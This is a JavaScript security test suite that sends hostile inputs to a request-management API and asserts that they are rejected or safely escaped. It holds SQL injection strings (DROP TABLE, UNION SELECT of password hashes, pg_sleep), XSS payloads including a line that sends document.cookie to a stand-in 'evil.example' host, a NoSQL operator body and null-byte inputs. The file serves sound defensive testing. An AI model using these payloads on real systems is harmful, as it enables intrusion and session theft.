// Entradas hostiles: inyección SQL, XSS guardado, bytes nulos, cuerpos enormes
// y campos que la API no espera. Nada de esto debe dar un 500, filtrar datos
// ni cambiar algo.

import assert from 'node:assert/strict';
import { after, before, test } from 'node:test';

import { ACCESOS, BASE, as, byCode, call, catalogs, cedulaNueva, createSolicitud, desactivar, nuevoAsesorCall, uniqueDocument } from '../lib/api.mjs';

const SQLI = [
  `' OR '1'='1`,
  `' OR 1=1--`,
  `1; DROP TABLE users;--`,
  `1' UNION SELECT username, password_hash FROM users--`,
  `%' OR nombre_cliente LIKE '%`,
  `'; SELECT pg_sleep(5);--`,
  `1) OR (1=1`,
  `\\'; --`,
  `$1`,
  `999999999999999999999999999999`,
  `-1`,
  `1e309`,
  `%00`,
  `%`,
  `___`,
];

let cat;
// Asesor de un solo uso para las pruebas que toman una solicitud.
let gestor;
before(async () => {
  cat = await catalogs();
  gestor = await nuevoAsesorCall('TIGO');
});
after(() => desactivar(ACCESOS, gestor.id));

test('inyección SQL en parámetros de búsqueda, informes, usuarios y catálogos', async () => {
  const lider = await as('lider');
  const asesor = await as('asesorCallTigo');
  const tienda = await as('asesorTiendaBogota');
  const nadie = (await lider.get(`/api/search?q=${encodeURIComponent('ZZQXJ NADIE SE LLAMA ASI')}&by=nombre`)).body.items.length;
  assert.equal(nadie, 0);

  for (const p of SQLI) {
    const e = encodeURIComponent(p);
    const intentos = [
      [lider, `/api/search?q=${e}`],
      [lider, `/api/search?q=${e}&by=nombre`],
      [lider, `/api/search?q=${e}&by=documento`],
      [lider, `/api/search?q=${e}&by=telefono`],
      [lider, `/api/search?q=${e}&by=id`],
      [lider, `/api/search?q=123456&by=${e}`],
      [lider, `/api/search/solicitudes/${e}`],
      [lider, `/api/reports/dashboard?range=${e}`],
      [lider, `/api/reports/dashboard?entidad=${e}`],
      [lider, `/api/users?q=${e}`],
      [lider, `/api/users?role=${e}`],
      [lider, `/api/users?estado=${e}`],
      [lider, `/api/users?entidad=${e}`],
      [lider, `/api/users?page=${e}&page_size=${e}`],
      [lider, `/api/catalogs/items?type=${e}`],
      [lider, `/api/mfa/users?q=${e}&page=${e}`],
      [asesor, `/api/queue?x=${e}`],
      [tienda, `/api/solicitudes/abierta?tipo_documento_id=${e}&numero_documento=${e}`],
    ];
    for (const [quien, path] of intentos) {
      const res = await quien.get(path);
      assert.ok(res.status < 500, `GET ${path} respondió ${res.status}`);
      assert.ok(res.ms < 2000, `GET ${path} tardó ${Math.round(res.ms)} ms: ¿se ejecutó el texto inyectado?`);
      const texto = JSON.stringify(res.body);
      assert.equal(/password_hash|\$2[aby]\$\d\d\$/.test(texto), false, `GET ${path} dejó ver una huella de contraseña`);
      assert.equal(/syntax error|pg_|SQLSTATE|pgx|relation "/i.test(texto), false, `GET ${path} dejó ver un error de la base`);
    }
    // Un texto que "siempre es verdadero" no trae toda la base.
    const todo = await lider.get(`/api/search?q=${e}&by=nombre`);
    if (todo.status === 200 && /OR|UNION|--/.test(p)) assert.equal(todo.body.items.length, 0, `"${p}" trajo ${todo.body.items.length} solicitudes`);
  }
  // La tabla sigue ahí.
  assert.equal((await lider.get('/api/users?page_size=1')).status, 200);
});

test('inyección SQL en el ingreso', async () => {
  // Con una cédula que no existe: probar contraseñas contra una cuenta real la bloquearía.
  const cedula = cedulaNueva();
  for (const p of SQLI) {
    for (const body of [{ username: p, password: 'x' }, { username: cedula, password: p }, { username: `${cedula}' --`, password: p }]) {
      const res = await call('POST', '/api/auth/login', { body });
      assert.ok([401, 423, 429].includes(res.status), `ingreso con ${JSON.stringify(body)} respondió ${res.status}`);
      assert.equal(res.body.access_token, undefined);
    }
  }
});

function solicitudValida(session, extra = {}) {
  const tienda = cat.TIENDA.find((t) => t.id === session.user.tienda_id);
  return {
    regional_id: tienda.parent_id,
    tienda_id: tienda.id,
    operacion_id: byCode(cat.OPERACION, 'TIGO').id,
    producto_id: cat.PRODUCTO[0].id,
    nombre_cliente: 'Cliente De Prueba',
    tipo_documento_id: byCode(cat.TIPO_DOCUMENTO, 'CC').id,
    numero_documento: uniqueDocument(),
    numero_contacto_1: '3001234567',
    numero_contacto_2: '',
    numero_qr: '3109876543',
    motivo_escalamiento_id: cat.MOTIVO_ESCALAMIENTO[0].id,
    ...extra,
  };
}

test('el formulario rechaza HTML, SQL y datos fuera de catálogo', async () => {
  const tienda = await as('asesorTiendaBogota');
  const malos = [
    { nombre_cliente: '<script>alert(1)</script>' },
    { nombre_cliente: `Robert'); DROP TABLE solicitudes_cancelacion;--` },
    { nombre_cliente: '<img src=x onerror=alert(1)>' },
    { numero_documento: `1' OR '1'='1` },
    { numero_contacto_1: '300123456' },
    { numero_contacto_1: `3001234567' --` },
    { numero_contacto_2: '30012345678' },
    { numero_qr: 'javascript:alert(1)' },
    { operacion_id: 999999999 },
    { producto_id: -1 },
    { tipo_documento_id: 0 },
    { regional_id: cat.REGIONAL.find((r) => r.id !== tienda.user.regional_id).id },
  ];
  // El cuerpo base sí se registra: cada rechazo de abajo es por el dato cambiado.
  const buena = await tienda.post('/api/solicitudes', solicitudValida(tienda));
  assert.equal(buena.status, 201, `el cuerpo base no se registró: ${JSON.stringify(buena.body)}`);
  for (const extra of malos) {
    const res = await tienda.post('/api/solicitudes', solicitudValida(tienda, extra));
    assert.ok([400, 403, 422].includes(res.status), `registro con ${JSON.stringify(extra)} respondió ${res.status}: ${JSON.stringify(res.body)}`);
  }
  // Campos que el formulario no tiene: nadie registra una solicitud ya gestionada o asignada.
  for (const extra of [{ estado_gestion: 'GESTIONADO' }, { assigned_agent_id: 1 }, { created_by_user_id: 1 }, { id: 1 }, { created_at: '2020-01-01T00:00:00Z' }]) {
    const res = await tienda.post('/api/solicitudes', solicitudValida(tienda, extra));
    assert.equal(res.status, 400, `registro con ${JSON.stringify(extra)} respondió ${res.status}`);
  }
});

test('XSS guardado: las observaciones viajan como datos, nunca como HTML', async () => {
  const id = await createSolicitud({ userKey: 'asesorTiendaBogota', operacion: 'TIGO' });
  const admin = gestor;
  const tomada = await admin.post(`/api/queue/${id}/take`);
  assert.equal(tomada.status, 200, JSON.stringify(tomada.body));
  try {
    const ataque = `<script>alert(document.cookie)</script><img src=x onerror="fetch('//evil.example/'+document.cookie)"> ' OR 1=1 -- {{7*7}} \${7*7}`;
    const guardar = await admin.patch(`/api/gestion/${id}`, { observacion: ataque });
    assert.equal(guardar.status, 200, JSON.stringify(guardar.body));
    assert.equal(guardar.body.solicitud.observaciones_gestion, ataque, 'el texto se guarda tal cual, sin interpretarse');

    // La respuesta es JSON, no se puede leer como HTML y no trae etiquetas sin escapar.
    const lector = await as('lider');
    const crudo = await fetch(`${BASE}/api/search/solicitudes/${id}`, { headers: { Authorization: `Bearer ${lector.token}` } });
    assert.match(crudo.headers.get('content-type'), /^application\/json/);
    assert.equal(crudo.headers.get('x-content-type-options'), 'nosniff');
    const texto = await crudo.text();
    assert.equal(texto.includes('<script>'), false, 'el cuerpo trae <script> sin escapar');
    assert.equal(texto.includes('<img'), false);
  } finally {
    const devuelta = await admin.post(`/api/gestion/${id}/devolver`, { observacion: 'Fin de la prueba de XSS' });
    assert.equal(devuelta.status, 200, JSON.stringify(devuelta.body));
  }
});

test('bytes nulos y caracteres de control no tumban el servicio', async () => {
  const id = await createSolicitud({ userKey: 'asesorTiendaBogota', operacion: 'TIGO' });
  const admin = gestor;
  assert.equal((await admin.post(`/api/queue/${id}/take`)).status, 200);
  try {
    for (const observacion of ['Texto con nulo \u0000 en medio', '\u0000\u0000\u0000\u0000\u0000\u0000', 'Control \u0001\u0002\u0008 raro']) {
      const res = await admin.patch(`/api/gestion/${id}`, { observacion });
      assert.ok(res.status < 500, `observación con caracteres de control respondió ${res.status}`);
      if (res.status === 200) assert.equal(res.body.solicitud.observaciones_gestion.includes('\u0000'), false);
    }
  } finally {
    await admin.post(`/api/gestion/${id}/devolver`, { observacion: 'Fin de la prueba de bytes nulos' });
  }
  const lider = await as('lider');
  for (const path of ['/api/search?q=abc%00def&by=nombre', '/api/users?q=abc%00def', '/api/search?q=%00%00%00%00']) {
    const res = await lider.get(path);
    assert.ok(res.status < 500, `GET ${path} respondió ${res.status}`);
  }
  // En un nombre el byte nulo se descarta: lo que se guarda es texto limpio.
  const cedulaNula = cedulaNueva();
  const nombre = await lider.post('/api/users', {
    username: cedulaNula,
    full_name: 'Nombre\u0000 Nulo',
    email: `nulo.${cedulaNula}@correo.com`,
    role: 'ASESOR_CALL',
    entidad_id: byCode(cat.OPERACION, 'TIGO').id,
  });
  assert.ok(nombre.status < 500, `usuario con byte nulo respondió ${nombre.status}`);
  if (nombre.status === 201) {
    assert.equal(nombre.body.user.full_name.includes('\u0000'), false);
    await desactivar('lider', nombre.body.user.id);
  }
  const tienda = await as('asesorTiendaBogota');
  const registro = await tienda.post('/api/solicitudes', solicitudValida(tienda, { nombre_cliente: 'Cliente\u0000 Con Nulo', numero_documento: `${uniqueDocument()}\u0000` }));
  assert.ok(registro.status < 500, `registro con byte nulo respondió ${registro.status}`);
});

test('cuerpos enormes, mal formados o con campos de más se rechazan', async () => {
  const tienda = await as('asesorTiendaBogota');
  const grande = await call('POST', '/api/solicitudes', { token: tienda.token, raw: JSON.stringify({ nombre_cliente: 'A'.repeat(2 * 1024 * 1024) }), headers: { 'Content-Type': 'application/json' } });
  assert.ok([400, 413].includes(grande.status), `cuerpo de 2 MB respondió ${grande.status}`);
  for (const raw of ['{', 'null', '[]', '"texto"', '{"a":1}{"b":2}', '{"nombre_cliente":{"$ne":null}}']) {
    const res = await call('POST', '/api/solicitudes', { token: tienda.token, raw, headers: { 'Content-Type': 'application/json' } });
    assert.ok([400, 422].includes(res.status), `cuerpo ${raw} respondió ${res.status}`);
  }
  const ingreso = await call('POST', '/api/auth/login', { raw: JSON.stringify({ username: '1'.repeat(3 * 1024 * 1024), password: 'x' }), headers: { 'Content-Type': 'application/json' } });
  assert.ok([400, 401, 413].includes(ingreso.status));
  const larga = await call('POST', '/api/auth/login', { body: { username: cedulaNueva(), password: 'x'.repeat(100000) } });
  assert.equal(larga.status, 401, 'una contraseña gigante no llega a calcularse');
  assert.ok(larga.ms < 1500);
});

test('una búsqueda costosa no se convierte en un recorrido de toda la tabla', async () => {
  const lider = await as('lider');
  for (const q of ['A A', 'DE LA', 'A E I', '% _', 'AAA', 'E E E E E E E E']) {
    const res = await lider.get(`/api/search?q=${encodeURIComponent(q)}&by=nombre`);
    assert.ok(res.status === 200 || res.status === 400, `"${q}" respondió ${res.status}`);
    assert.ok(res.ms < 800, `buscar "${q}" tardó ${Math.round(res.ms)} ms`);
    if (res.status === 200) assert.ok(res.body.items.length <= 50, 'la búsqueda siempre viene paginada');
  }
});
